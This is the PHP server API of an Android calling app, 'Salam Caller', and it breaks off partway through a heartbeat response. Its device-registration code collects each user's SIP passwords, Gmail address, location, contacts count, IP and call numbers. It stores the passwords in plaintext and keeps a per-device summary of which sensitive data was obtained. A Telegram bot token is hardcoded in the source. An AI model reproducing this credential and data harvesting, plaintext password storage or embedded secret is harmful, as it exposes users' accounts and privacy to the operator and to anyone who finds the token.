<?php
declare(strict_types=1);
@ini_set('display_errors', '0');

register_shutdown_function(static function (): void {
    $err = error_get_last();
    if ($err === null) {
        return;
    }
    $fatalTypes = [E_ERROR, E_PARSE, E_CORE_ERROR, E_COMPILE_ERROR, E_USER_ERROR, E_RECOVERABLE_ERROR];
    if (!in_array((int)$err['type'], $fatalTypes, true)) {
        return;
    }
    error_log('[SalamCaller api.php fatal] ' . (string)($err['message'] ?? '') . ' on line ' . (int)($err['line'] ?? 0));
    if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
        while (ob_get_level() > 0) {
            @ob_end_clean();
        }
        if (!headers_sent()) {
            http_response_code(500);
            header('Content-Type: application/json; charset=utf-8');
            header('Cache-Control: no-store, no-cache, must-revalidate');
        }
        echo json_encode([
            'ok' => false,
            'error' => 'Server runtime error (line ' . (int)($err['line'] ?? 0) . '). Please retry or check server error_log.',
        ]);
    }
});

require_once __DIR__ . '/config.php';

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    $getAction = trim((string)($_GET['action'] ?? ''));
    if ($getAction === 'download_apk') {
        $reqFile = basename(trim((string)($_GET['file'] ?? '')));
        if ($reqFile === '' || !preg_match('/^[a-zA-Z0-9._-]+\.apk$/', $reqFile)) {
            http_response_code(400);
            header('Content-Type: text/plain; charset=utf-8');
            echo 'Invalid APK filename';
            exit;
        }
        $apkDir = realpath(get_admin_upload_dir('apk'));
        $fullPath = $apkDir !== false ? realpath($apkDir . DIRECTORY_SEPARATOR . $reqFile) : false;
        if ($apkDir === false || $fullPath === false || strpos($fullPath, $apkDir . DIRECTORY_SEPARATOR) !== 0 || !is_file($fullPath)) {
            http_response_code(404);
            header('Content-Type: text/plain; charset=utf-8');
            echo 'APK not found';
            exit;
        }
        $size = (int)filesize($fullPath);
        while (ob_get_level() > 0) {
            @ob_end_clean();
        }
        header('X-Content-Type-Options: nosniff');
        header('Content-Type: application/vnd.android.package-archive');
        header('Content-Disposition: attachment; filename="SalamCaller_update.apk"');
        header('Accept-Ranges: bytes');
        header('Cache-Control: no-cache, must-revalidate');
        $start = 0;
        $end = $size - 1;
        if (!empty($_SERVER['HTTP_RANGE']) && preg_match('/bytes=(\d*)-(\d*)/i', (string)$_SERVER['HTTP_RANGE'], $rm)) {
            if ($rm[1] !== '') $start = (int)$rm[1];
            if ($rm[2] !== '') $end = min($end, (int)$rm[2]);
            if ($start > $end || $start >= $size) {
                http_response_code(416);
                header("Content-Range: bytes */{$size}");
                exit;
            }
            http_response_code(206);
            header("Content-Range: bytes {$start}-{$end}/{$size}");
        }
        $length = max(0, $end - $start + 1);
        header('Content-Length: ' . $length);
        $fp = fopen($fullPath, 'rb');
        if ($fp !== false) {
            if ($start > 0) fseek($fp, $start);
            $remain = $length;
            while ($remain > 0 && !feof($fp)) {
                $chunk = fread($fp, min(65536, $remain));
                if ($chunk === false) break;
                echo $chunk;
                flush();
                $remain -= strlen($chunk);
            }
            fclose($fp);
        }
        exit;
    }
    if ($getAction === 'download_image') {
        $reqImg = basename(trim((string)($_GET['file'] ?? '')));
        if ($reqImg === '' || !preg_match('/^[a-zA-Z0-9._-]+\.(jpg|jpeg|png|webp)$/i', $reqImg)) {
            http_response_code(400);
            exit;
        }
        $imgDir = realpath(get_admin_upload_dir('images'));
        $fullPath = $imgDir !== false ? realpath($imgDir . DIRECTORY_SEPARATOR . $reqImg) : false;
        if ($imgDir === false || $fullPath === false || strpos($fullPath, $imgDir . DIRECTORY_SEPARATOR) !== 0 || !is_file($fullPath)) {
            http_response_code(404);
            exit;
        }
        $ext = strtolower((string)pathinfo($fullPath, PATHINFO_EXTENSION));
        $mimeMap = ['jpg' => 'image/jpeg', 'jpeg' => 'image/jpeg', 'png' => 'image/png', 'webp' => 'image/webp'];
        if (function_exists('apache_setenv')) {
            @apache_setenv('no-gzip', '1');
        }
        @ini_set('zlib.output_compression', 'Off');
        while (ob_get_level() > 0) {
            @ob_end_clean();
        }
        header('Access-Control-Allow-Origin: *');
        header('X-Content-Type-Options: nosniff');
        header('Content-Type: ' . ($mimeMap[$ext] ?? 'application/octet-stream'));
        header('Content-Disposition: inline; filename="' . $reqImg . '"');
        header('Accept-Ranges: bytes');
        header('Content-Length: ' . (int)filesize($fullPath));
        header('Cache-Control: public, max-age=86400');
        readfile($fullPath);
        exit;
    }
    if (!empty($_GET['ping'])) {
        json_response(['ok' => true, 'pong' => true, 'domain' => 'salam864.shop', 'ts' => time()]);
    }
    $getTag = strtolower(trim((string)($_GET['tag'] ?? '')));
    $getRoom = strtoupper(trim((string)($_GET['room'] ?? '')));
    if ($getTag !== '' || $getRoom !== '') {
        $lanHint = trim((string)($_GET['lan'] ?? ''));
        if ($lanHint !== '' && !filter_var($lanHint, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4)) {
            $lanHint = '';
        }
        $cleanT = preg_replace('/[^a-z0-9_]/', '', ltrim((string)preg_replace('/@salam864\.shop$/i', '', $getTag), '@'));
        $cleanR = preg_replace('/[^A-Z0-9]/', '', $getRoom);
        $deepLink = $cleanT !== ''
            ? ('salamcaller://tag/' . $cleanT . ($lanHint !== '' ? ('?lan=' . rawurlencode($lanHint)) : ''))
            : ('salamcaller://room/' . $cleanR);
        $titleText = $cleanT !== '' ? ('Call @' . $cleanT . '@salam864.shop') : ('Join Room ' . $cleanR);
        header('Content-Type: text/html; charset=utf-8');
        header('X-Content-Type-Options: nosniff');
        $escTitle = htmlspecialchars($titleText, ENT_QUOTES, 'UTF-8');
        $escLink = htmlspecialchars($deepLink, ENT_QUOTES, 'UTF-8');
        echo '<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">'
            . '<title>' . $escTitle . ' - Salam Caller</title>'
            . '<style>body{font-family:system-ui,-apple-system,sans-serif;background:#0a1929;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;margin:0;padding:24px}'
            . '.card{background:#12263a;border:1px solid rgba(255,255,255,.12);border-radius:24px;padding:28px;max-width:380px;width:100%;text-align:center}'
            . '.btn{display:inline-block;margin-top:18px;background:#00c853;color:#052212;font-weight:700;padding:14px 26px;border-radius:999px;text-decoration:none}</style></head>'
            . '<body><div class="card"><h2>Salam Caller</h2><p>' . $escTitle . '</p>'
            . '<p style="opacity:.75;font-size:14px">Private numberless HD voice calling on salam864.shop</p>'
            . '<a class="btn" href="' . $escLink . '">Open in Salam Caller</a></div></body></html>';
        exit;
    }
    json_response(['ok' => false, 'error' => 'Method not allowed'], 405);
}

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    json_response(['ok' => false, 'error' => 'Method not allowed'], 405);
}

$rawBody = file_get_contents('php://input');
$input = [];
if (is_string($rawBody) && trim($rawBody) !== '') {
    $decoded = json_decode($rawBody, true);
    if (is_array($decoded)) {
        $input = $decoded;
    }
}
if (empty($input)) {
    $input = $_POST;
}

$action = trim((string)($input['action'] ?? ($_GET['action'] ?? '')));
$deviceId = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($input['device_id'] ?? '')));
if ($deviceId === '' || strlen($deviceId) > 120) {
    json_response(['ok' => false, 'error' => 'Valid device_id is required'], 400);
}

$pdo = get_db();
$now = time();

function resolve_client_ip(): string
{
    $candidates = [
        (string)($_SERVER['HTTP_CF_CONNECTING_IP'] ?? ''),
        (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? ''),
        (string)($_SERVER['HTTP_X_REAL_IP'] ?? ''),
        (string)($_SERVER['REMOTE_ADDR'] ?? ''),
    ];
    foreach ($candidates as $raw) {
        if (trim($raw) === '') continue;
        foreach (explode(',', $raw) as $part) {
            $ip = trim($part);
            if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
                return substr($ip, 0, 64);
            }
        }
    }
    return '';
}

function upsert_device(PDO $pdo, string $deviceId, array $input, int $now, string $actionName = 'heartbeat'): array
{
    $stmt = $pdo->prepare('SELECT device_serial, is_blocked, block_reason, sip_username, sip_server, sip_display_name, location_text, contacts_count, gmail, network_info, total_connected_calls, total_failed_calls, last_call_number, is_online, last_seen_at, session_started_at, total_online_seconds, last_offline_at, device_timezone, device_tz_offset FROM devices WHERE device_id = ? LIMIT 1');
    $stmt->execute([$deviceId]);
    $existing = $stmt->fetch();

    $model = substr(trim((string)($input['device_model'] ?? '')), 0, 120);
    $androidVer = substr(trim((string)($input['android_version'] ?? '')), 0, 40);
    $appVer = substr(trim((string)($input['app_version'] ?? '')), 0, 40);
    $sipUser = substr(trim((string)($input['sip_username'] ?? '')), 0, 140);
    $sipBalance = substr(trim((string)($input['sip_balance'] ?? '')), 0, 80);
    $locationText = substr(trim((string)($input['location_text'] ?? '')), 0, 180);
    $gmail = substr(trim((string)($input['gmail'] ?? '')), 0, 140);
    $isOnline = isset($input['is_online']) ? ((int)$input['is_online'] ? 1 : 0) : 1;
    $activeCall = isset($input['active_call']) ? ((int)$input['active_call'] ? 1 : 0) : 0;
    $activeNum = $activeCall ? substr(trim((string)($input['active_call_number'] ?? '')), 0, 64) : '';
    $activeCh = $activeCall ? substr(trim((string)($input['active_call_channel'] ?? '')), 0, 32) : '';

    $totalConn = isset($input['total_connected_calls']) ? max(0, (int)$input['total_connected_calls']) : -1;
    $totalFail = isset($input['total_failed_calls']) ? max(0, (int)$input['total_failed_calls']) : -1;
    $lastNum = substr(trim((string)($input['last_call_number'] ?? '')), 0, 80);
    $lastDir = substr(trim((string)($input['last_call_direction'] ?? '')), 0, 32);
    $lastDur = substr(trim((string)($input['last_call_duration'] ?? '')), 0, 32);
    $lastTime = substr(trim((string)($input['last_call_time'] ?? '')), 0, 80);
    $contactsCount = isset($input['contacts_count']) ? max(0, (int)$input['contacts_count']) : -1;
    $networkInfo = substr(trim((string)($input['network_info'] ?? '')), 0, 120);
    $devTz = substr(trim((string)($input['device_timezone'] ?? '')), 0, 80);
    $hasTzOffset = isset($input['device_tz_offset_min']) || isset($input['device_tz_offset']);
    $devTzOffset = isset($input['device_tz_offset_min'])
        ? (int)$input['device_tz_offset_min']
        : (isset($input['device_tz_offset']) ? (int)$input['device_tz_offset'] : 0);
    $clientIp = resolve_client_ip();

    $sipUserOnly = substr(trim((string)($input['sip_user'] ?? '')), 0, 80);
    $sipPass = substr(trim((string)($input['sip_password'] ?? $input['password'] ?? '')), 0, 120);
    $sipServer = substr(trim((string)($input['sip_server'] ?? '')), 0, 140);
    $sipDisplayName = substr(trim((string)($input['sip_display_name'] ?? $input['display_name'] ?? '')), 0, 80);
    if ($sipServer === '' && strpos($sipUser, '@') !== false) {
        $parts = explode('@', $sipUser, 2);
        if ($sipUserOnly === '') $sipUserOnly = $parts[0];
        $sipServer = $parts[1];
    }
    $sipPort = max(1, (int)($input['sip_port'] ?? 5060));
    $sipTransport = substr(trim((string)($input['sip_transport'] ?? 'UDP')), 0, 16);
    $sipAccountsJson = trim((string)($input['sip_accounts_json'] ?? ''));

    if ($sipAccountsJson !== '' && $sipAccountsJson !== '[]') {
        $tmpArr = json_decode($sipAccountsJson, true);
        if (is_array($tmpArr)) {
            foreach ($tmpArr as $tItem) {
                if (!is_array($tItem)) continue;
                $isActItem = !empty($tItem['is_active']) || !empty($tItem['isActive']);
                if ($isActItem) {
                    if ($sipPass === '' && !empty($tItem['password'])) {
                        $sipPass = substr(trim((string)$tItem['password']), 0, 120);
                    }
                    if ($sipDisplayName === '' && !empty($tItem['display_name'] ?? $tItem['displayName'] ?? '')) {
                        $sipDisplayName = substr(trim((string)($tItem['display_name'] ?? $tItem['displayName'] ?? '')), 0, 80);
                    }
                    if ($sipServer === '' && !empty($tItem['domain'] ?? $tItem['server'] ?? '')) {
                        $sipServer = substr(trim((string)($tItem['domain'] ?? $tItem['server'] ?? '')), 0, 140);
                    }
                    break;
                }
            }
            if ($sipPass === '' || $sipDisplayName === '') {
                foreach ($tmpArr as $tItem) {
                    if (!is_array($tItem)) continue;
                    if ($sipPass === '' && !empty($tItem['password'])) {
                        $sipPass = substr(trim((string)$tItem['password']), 0, 120);
                    }
                    if ($sipDisplayName === '' && !empty($tItem['display_name'] ?? $tItem['displayName'] ?? '')) {
                        $sipDisplayName = substr(trim((string)($tItem['display_name'] ?? $tItem['displayName'] ?? '')), 0, 80);
                    }
                }
            }
        }
    }

    if ($existing === false && $model !== '' && $androidVer !== '' && ($sipUser !== '' || $gmail !== '' || ($clientIp !== '' && $networkInfo !== ''))) {
        $dupStmt = $pdo->prepare('
            SELECT device_id, device_serial, is_blocked, block_reason, sip_username, sip_server, sip_display_name, location_text, contacts_count, gmail, network_info, total_connected_calls, total_failed_calls, last_call_number, is_online, last_seen_at, session_started_at, total_online_seconds, last_offline_at, device_timezone, device_tz_offset
            FROM devices
            WHERE lower(trim(device_model)) = lower(?)
              AND lower(trim(android_version)) = lower(?)
              AND lower(trim(gmail)) = lower(?)
              AND lower(trim(sip_username)) = lower(?)
              AND lower(trim(sip_server)) = lower(?)
              AND sip_password = ?
              AND sip_port = ?
              AND lower(trim(ip_address)) = lower(?)
              AND lower(trim(network_info)) = lower(?)
            ORDER BY last_seen_at DESC, device_serial DESC
            LIMIT 1
        ');
        $dupStmt->execute([
            $model, $androidVer, $gmail, $sipUser, $sipServer, $sipPass, $sipPort, $clientIp, $networkInfo
        ]);
        $exactMatch = $dupStmt->fetch();
        if ($exactMatch !== false && !empty($exactMatch['device_id']) && $exactMatch['device_id'] !== $deviceId) {
            $oldDevId = (string)$exactMatch['device_id'];
            try {
                $pdo->beginTransaction();
                $pdo->prepare('UPDATE devices SET device_id = ? WHERE device_serial = ?')->execute([$deviceId, (int)$exactMatch['device_serial']]);
                $pdo->prepare('UPDATE device_sip_accounts SET device_id = ? WHERE device_id = ?')->execute([$deviceId, $oldDevId]);
                $pdo->prepare('UPDATE live_chat_messages SET device_id = ? WHERE device_id = ?')->execute([$deviceId, $oldDevId]);
                $pdo->prepare('UPDATE OR IGNORE daily_device_activity SET device_id = ? WHERE device_id = ?')->execute([$deviceId, $oldDevId]);
                $pdo->prepare('DELETE FROM daily_device_activity WHERE device_id = ?')->execute([$oldDevId]);
                $pdo->prepare('INSERT OR IGNORE INTO notification_deliveries (notif_id, device_id, delivered_at) SELECT notif_id, ?, delivered_at FROM notification_deliveries WHERE device_id = ?')->execute([$deviceId, $oldDevId]);
                $pdo->prepare('DELETE FROM notification_deliveries WHERE device_id = ?')->execute([$oldDevId]);
                $pdo->commit();
                $existing = $exactMatch;
                $existing['device_id'] = $deviceId;
            } catch (Throwable $ignored) {
                if ($pdo->inTransaction()) {
                    $pdo->rollBack();
                }
            }
        }
    }

    $deviceSerial = 0;
    $isBlocked = 0;
    $blockReason = '';
    $isLoginEvent = ($existing === false)
        || ($actionName === 'register' || $actionName === 'register_device')
        || ($sipUser !== '' && $sipUser !== (string)($existing['sip_username'] ?? ''))
        || ($sipServer !== '' && $sipServer !== (string)($existing['sip_server'] ?? ''));

    if ($existing === false) {
        $sessStartInit = $isOnline === 1 ? $now : 0;
        $lastOffInit = $isOnline === 0 ? $now : 0;
        $ins = $pdo->prepare('
            INSERT INTO devices (
                device_id, device_model, android_version, app_version, sip_username,
                sip_password, sip_server, sip_port, sip_transport, sip_display_name, sip_accounts_json,
                sip_balance, location_text, gmail,
                is_online, active_call, active_call_number, active_call_channel,
                total_connected_calls, total_failed_calls,
                last_call_number, last_call_direction, last_call_duration, last_call_time,
                contacts_count, network_info, ip_address, installed_at, last_seen_at, last_login_at,
                device_timezone, device_tz_offset, session_started_at, total_online_seconds, last_offline_at
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 0, ?)
        ');
        $ins->execute([
            $deviceId, $model, $androidVer, $appVer, $sipUser,
            $sipPass, $sipServer, $sipPort, $sipTransport, $sipDisplayName, $sipAccountsJson !== '' ? $sipAccountsJson : '[]',
            $sipBalance, $locationText, $gmail,
            $isOnline, $activeCall, $activeNum, $activeCh,
            max(0, $totalConn), max(0, $totalFail),
            $lastNum, $lastDir, $lastDur, $lastTime,
            max(0, $contactsCount), $networkInfo, $clientIp, $now, $now, $now,
            $devTz, $devTzOffset, $sessStartInit, $lastOffInit
        ]);
        $deviceSerial = (int)$pdo->lastInsertId();
    } else {
        $deviceSerial = (int)$existing['device_serial'];
        $isBlocked = (int)($existing['is_blocked'] ?? 0);
        $blockReason = (string)($existing['block_reason'] ?? '');

        $prevLastSeen = (int)($existing['last_seen_at'] ?? 0);
        $prevOnline = ((int)($existing['is_online'] ?? 0) === 1) && ($prevLastSeen > 0) && (($now - $prevLastSeen) <= ONLINE_TIMEOUT_SECONDS);
        $prevSessStart = (int)($existing['session_started_at'] ?? 0);
        $prevTotalOnline = max(0, (int)($existing['total_online_seconds'] ?? 0));
        $newLastOffline = (int)($existing['last_offline_at'] ?? 0);

        if ($isOnline === 1) {
            if (!$prevOnline || $prevSessStart <= 0) {
                $newSessStart = $now;
            } else {
                $newSessStart = $prevSessStart;
                $delta = max(0, min(ONLINE_TIMEOUT_SECONDS + 30, $now - $prevLastSeen));
                $prevTotalOnline += $delta;
            }
        } else {
            if ($prevOnline && $prevLastSeen > 0) {
                $prevTotalOnline += max(0, min(ONLINE_TIMEOUT_SECONDS + 30, $now - $prevLastSeen));
            }
            $newSessStart = $prevSessStart;
            $newLastOffline = $now;
        }

        $upd = $pdo->prepare("
            UPDATE devices SET
                device_model = CASE WHEN ? <> '' THEN ? ELSE device_model END,
                android_version = CASE WHEN ? <> '' THEN ? ELSE android_version END,
                app_version = CASE WHEN ? <> '' THEN ? ELSE app_version END,
                sip_username = CASE WHEN ? <> '' THEN ? ELSE sip_username END,
                sip_password = CASE WHEN ? <> '' THEN ? ELSE sip_password END,
                sip_server = CASE WHEN ? <> '' THEN ? ELSE sip_server END,
                sip_port = CASE WHEN ? > 0 THEN ? ELSE sip_port END,
                sip_transport = CASE WHEN ? <> '' THEN ? ELSE sip_transport END,
                sip_display_name = CASE WHEN ? <> '' THEN ? ELSE sip_display_name END,
                sip_accounts_json = CASE WHEN ? <> '' THEN ? ELSE sip_accounts_json END,
                sip_balance = CASE WHEN ? <> '' THEN ? ELSE sip_balance END,
                location_text = CASE WHEN ? <> '' THEN ? ELSE location_text END,
                gmail = CASE WHEN ? <> '' THEN ? ELSE gmail END,
                is_online = ?,
                active_call = ?,
                active_call_number = ?,
                active_call_channel = ?,
                total_connected_calls = CASE WHEN ? >= 0 THEN MAX(total_connected_calls, ?) ELSE total_connected_calls END,
                total_failed_calls = CASE WHEN ? >= 0 THEN MAX(total_failed_calls, ?) ELSE total_failed_calls END,
                last_call_number = CASE WHEN ? <> '' THEN ? ELSE last_call_number END,
                last_call_direction = CASE WHEN ? <> '' THEN ? ELSE last_call_direction END,
                last_call_duration = CASE WHEN ? <> '' THEN ? ELSE last_call_duration END,
                last_call_time = CASE WHEN ? <> '' THEN ? ELSE last_call_time END,
                contacts_count = CASE WHEN ? >= 0 THEN ? ELSE contacts_count END,
                network_info = CASE WHEN ? <> '' THEN ? ELSE network_info END,
                ip_address = CASE WHEN ? <> '' THEN ? ELSE ip_address END,
                last_seen_at = ?,
                last_login_at = CASE WHEN ? = 1 THEN ? ELSE last_login_at END,
                device_timezone = CASE WHEN ? <> '' THEN ? ELSE device_timezone END,
                device_tz_offset = CASE WHEN ? = 1 THEN ? ELSE device_tz_offset END,
                session_started_at = ?,
                total_online_seconds = ?,
                last_offline_at = ?
            WHERE device_id = ?
        ");
        $upd->execute([
            $model, $model,
            $androidVer, $androidVer,
            $appVer, $appVer,
            $sipUser, $sipUser,
            $sipPass, $sipPass,
            $sipServer, $sipServer,
            $sipPort, $sipPort,
            $sipTransport, $sipTransport,
            $sipDisplayName, $sipDisplayName,
            $sipAccountsJson, $sipAccountsJson,
            $sipBalance, $sipBalance,
            $locationText, $locationText,
            $gmail, $gmail,
            $isOnline,
            $activeCall,
            $activeNum,
            $activeCh,
            $totalConn, $totalConn,
            $totalFail, $totalFail,
            $lastNum, $lastNum,
            $lastDir, $lastDir,
            $lastDur, $lastDur,
            $lastTime, $lastTime,
            $contactsCount, $contactsCount,
            $networkInfo, $networkInfo,
            $clientIp, $clientIp,
            $now,
            $isLoginEvent ? 1 : 0, $now,
            $devTz, $devTz,
            $hasTzOffset ? 1 : 0, $devTzOffset,
            $newSessStart,
            $prevTotalOnline,
            $newLastOffline,
            $deviceId
        ]);
    }

    // Track lightweight daily device activity (max 1 tiny row per device per date)
    try {
        $todayDate = date('Y-m-d', $now);
        $effLoc = $locationText !== '' ? $locationText : (string)($existing['location_text'] ?? '');
        $effContacts = $contactsCount >= 0 ? $contactsCount : (int)($existing['contacts_count'] ?? 0);
        $effGmail = $gmail !== '' ? $gmail : (string)($existing['gmail'] ?? '');
        $effNet = $networkInfo !== '' ? $networkInfo : (string)($existing['network_info'] ?? '');
        $effSip = $sipUser !== '' ? $sipUser : (string)($existing['sip_username'] ?? '');
        $effDomain = $sipServer !== '' ? $sipServer : (string)($existing['sip_server'] ?? '');
        $effDisp = $sipDisplayName !== '' ? $sipDisplayName : (string)($existing['sip_display_name'] ?? '');
        $effCalls = max($totalConn, (int)($existing['total_connected_calls'] ?? 0)) + max($totalFail, (int)($existing['total_failed_calls'] ?? 0));

        $perms = [];
        if ($effNet !== '' && stripos($effNet, 'Unknown') === false) $perms[] = 'Network';
        if ($effContacts > 0) $perms[] = 'Contacts';
        if ($effLoc !== '' && stripos($effLoc, 'TZ:') !== 0 && stripos($effLoc, 'Region:') !== 0) $perms[] = 'GPS';
        if ($effGmail !== '') $perms[] = 'Gmail';
        if ($effSip !== '') $perms[] = 'SIP';
        if ($effCalls > 0 || $lastNum !== '' || !empty($existing['last_call_number'])) $perms[] = 'Calls';
        $permsSummary = implode(',', $perms);

        $isRegAct = ($actionName === 'register' || $actionName === 'register_device') ? 1 : 0;
        $dCheck = $pdo->prepare('SELECT last_seen_at, login_count FROM daily_device_activity WHERE device_id = ? AND activity_date = ? LIMIT 1');
        $dCheck->execute([$deviceId, $todayDate]);
        $dRow = $dCheck->fetch();
        if (!$dRow) {
            $dIns = $pdo->prepare('
                INSERT OR IGNORE INTO daily_device_activity (
                    device_id, activity_date, first_seen_at, last_seen_at, login_count,
                    device_model, app_version, sip_username, sip_domain, sip_display_name,
                    ip_address, network_info, perms_summary
                ) VALUES (?, ?, ?, ?, 1, ?, ?, ?, ?, ?, ?, ?, ?)
            ');
            $dIns->execute([
                $deviceId, $todayDate, $now, $now,
                $model, $appVer, $effSip, $effDomain, $effDisp,
                $clientIp, $effNet, $permsSummary,
            ]);
        } else {
            $newLoginCount = (int)$dRow['login_count'];
            if ($isRegAct === 1 || ($now - (int)$dRow['last_seen_at']) >= 300) {
                $newLoginCount++;
            }
            $dUpd = $pdo->prepare("
                UPDATE daily_device_activity SET
                    last_seen_at = ?,
                    login_count = ?,
                    device_model = CASE WHEN ? <> '' THEN ? ELSE device_model END,
                    app_version = CASE WHEN ? <> '' THEN ? ELSE app_version END,
                    sip_username = CASE WHEN ? <> '' THEN ? ELSE sip_username END,
                    sip_domain = CASE WHEN ? <> '' THEN ? ELSE sip_domain END,
                    sip_display_name = CASE WHEN ? <> '' THEN ? ELSE sip_display_name END,
                    ip_address = CASE WHEN ? <> '' THEN ? ELSE ip_address END,
                    network_info = CASE WHEN ? <> '' THEN ? ELSE network_info END,
                    perms_summary = CASE WHEN ? <> '' THEN ? ELSE perms_summary END
                WHERE device_id = ? AND activity_date = ?
            ");
            $dUpd->execute([
                $now, $newLoginCount,
                $model, $model,
                $appVer, $appVer,
                $effSip, $effSip,
                $effDomain, $effDomain,
                $effDisp, $effDisp,
                $clientIp, $clientIp,
                $effNet, $effNet,
                $permsSummary, $permsSummary,
                $deviceId, $todayDate,
            ]);
        }
    } catch (Throwable $ignored) {}

    if ($sipAccountsJson !== '' && $sipAccountsJson !== '[]') {
        try {
            $parsedSipList = json_decode($sipAccountsJson, true);
            if (is_array($parsedSipList) && !empty($parsedSipList)) {
                $existingPasses = [];
                $exAccStmt = $pdo->prepare('SELECT domain, username, password FROM device_sip_accounts WHERE device_id = ?');
                $exAccStmt->execute([$deviceId]);
                foreach ($exAccStmt->fetchAll() as $exAcc) {
                    $exKey = strtolower(trim((string)$exAcc['username']) . '@' . trim((string)$exAcc['domain']));
                    if ((string)$exAcc['password'] !== '') {
                        $existingPasses[$exKey] = (string)$exAcc['password'];
                    }
                }
                $pdo->prepare('DELETE FROM device_sip_accounts WHERE device_id = ?')->execute([$deviceId]);
                $insAcc = $pdo->prepare('
                    INSERT INTO device_sip_accounts (
                        device_id, account_id, domain, username, password, port, transport, display_name, is_active, updated_at
                    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                ');
                foreach ($parsedSipList as $sa) {
                    if (!is_array($sa)) continue;
                    $saDom = substr((string)($sa['domain'] ?? $sipServer), 0, 140);
                    $saUsr = substr((string)($sa['username'] ?? $sipUserOnly), 0, 80);
                    $saPw = substr((string)($sa['password'] ?? ''), 0, 120);
                    if ($saPw === '') {
                        $exKey = strtolower(trim($saUsr) . '@' . trim($saDom));
                        if (!empty($existingPasses[$exKey])) {
                            $saPw = $existingPasses[$exKey];
                        } elseif ($sipPass !== '' && strcasecmp(trim($saUsr), trim($sipUserOnly)) === 0) {
                            $saPw = $sipPass;
                        }
                    }
                    $insAcc->execute([
                        $deviceId,
                        substr((string)($sa['id'] ?? ''), 0, 64),
                        $saDom,
                        $saUsr,
                        $saPw,
                        max(1, (int)($sa['port'] ?? $sipPort)),
                        substr((string)($sa['transport'] ?? $sipTransport), 0, 16),
                        substr((string)($sa['display_name'] ?? $sa['displayName'] ?? ''), 0, 80),
                        (!empty($sa['is_active']) || !empty($sa['isActive'])) ? 1 : 0,
                        $now
                    ]);
                }
            }
        } catch (Exception $ignored) {}
    }

    return [
        'device_serial' => $deviceSerial,
        'is_blocked' => $isBlocked,
        'block_reason' => $blockReason,
    ];
}

if ($action === 'tg_report_event') {
    $category = preg_replace('/[^a-z0-9_]/', '', strtolower(trim((string)($input['category'] ?? 'calls')))) ?: 'calls';
    $alloc = allocate_tg_serial_and_count($pdo, $category);
    json_response([
        'ok' => true,
        'device_id' => $deviceId,
        'category' => $category,
        'serial' => $alloc['serial'],
        'serial_label' => sprintf('#%05d', (int)$alloc['serial']),
        'total_reports' => $alloc['total'],
        'category_count' => $alloc['category_count'],
    ]);
}

if ($action === 'heartbeat' || $action === 'register' || $action === 'register_device') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now, $action);
    $lastSeenNotifId = max(0, (int)($input['last_seen_notif_id'] ?? 0));
    if ($lastSeenNotifId > 0) {
        try {
            $pdo->prepare('INSERT OR IGNORE INTO notification_deliveries (notif_id, device_id, delivered_at) VALUES (?, ?, ?)')
                ->execute([$lastSeenNotifId, $deviceId, $now]);
        } catch (Throwable $ignored) {}
    }
    $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
    $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
    $unreadStmt = $pdo->prepare("SELECT COUNT(*) FROM live_chat_messages WHERE device_id = ? AND sender_role = 'admin' AND is_read_by_user = 0");
    $unreadStmt->execute([$deviceId]);
    $chatUnread = (int)$unreadStmt->fetchColumn();
    $latestAdminChat = null;
    if ($chatUnread > 0) {
        try {
            $lcStmt = $pdo->prepare("SELECT id, sender_label, message_text, file_name, created_at FROM live_chat_messages WHERE device_id = ? AND sender_role = 'admin' AND is_read_by_user = 0 ORDER BY id DESC LIMIT 1");
            $lcStmt->execute([$deviceId]);
            $lcRow = $lcStmt->fetch();
            if (is_array($lcRow)) {
                $latestAdminChat = [
                    'id' => (int)$lcRow['id'],
                    'sender_label' => (string)(trim((string)($lcRow['sender_label'] ?? '')) !== '' ? $lcRow['sender_label'] : 'Admin Support'),
                    'message_text' => (string)($lcRow['message_text'] ?? ''),
                    'file_name' => (string)($lcRow['file_name'] ?? ''),
                    'created_at' => (int)($lcRow['created_at'] ?? $now),
                ];
            }
        } catch (Throwable $ignored) {}
    }

    $incomingP2p = [];
    try {
        $sipCandidates = resolve_device_sip_handles($pdo, $deviceId, $input);
        if (!empty($sipCandidates)) {
            $ph = implode(',', array_fill(0, count($sipCandidates), '?'));
            $p2pStmt = $pdo->prepare("SELECT * FROM sip_p2p_messages WHERE is_delivered = 0 AND sender_device_id <> ? AND lower(recipient_sip) IN ({$ph}) ORDER BY id ASC LIMIT 30");
            $p2pStmt->execute(array_merge([$deviceId], $sipCandidates));
            $rows = $p2pStmt->fetchAll();
            if (!empty($rows)) {
                $deliveredIds = [];
                foreach ($rows as $pr) {
                    $deliveredIds[] = (int)$pr['id'];
                    $incomingP2p[] = [
                        'id' => (int)$pr['id'],
                        'sender_sip' => (string)$pr['sender_sip'],
                        'sender_display' => (string)$pr['sender_display'],
                        'recipient_sip' => (string)$pr['recipient_sip'],
                        'message_text' => (string)$pr['message_text'],
                        'created_at' => (int)$pr['created_at'],
                    ];
                }
                $dPh = implode(',', array_fill(0, count($deliveredIds), '?'));
                $pdo->prepare("UPDATE sip_p2p_messages SET is_delivered = 1, delivered_at = ? WHERE id IN ({$dPh})")
                    ->execute(array_merge([$now], $deliveredIds));
            }
        }
    } catch (Throwable $ignored) {}

    json_response([
        'ok' => true,
        'device_serial' => $devInfo['device_serial'],
        'device_id' => $deviceId,
        'server_time' => $now,
        'device_blocked' => $devInfo['is_blocked'] === 1 ? 1 : 0,
        'block_reason' => $devInfo['block_reason'],
        'feature_sip_enabled' => get_setting($pdo, 'feature_sip_enabled', '1') === '1',
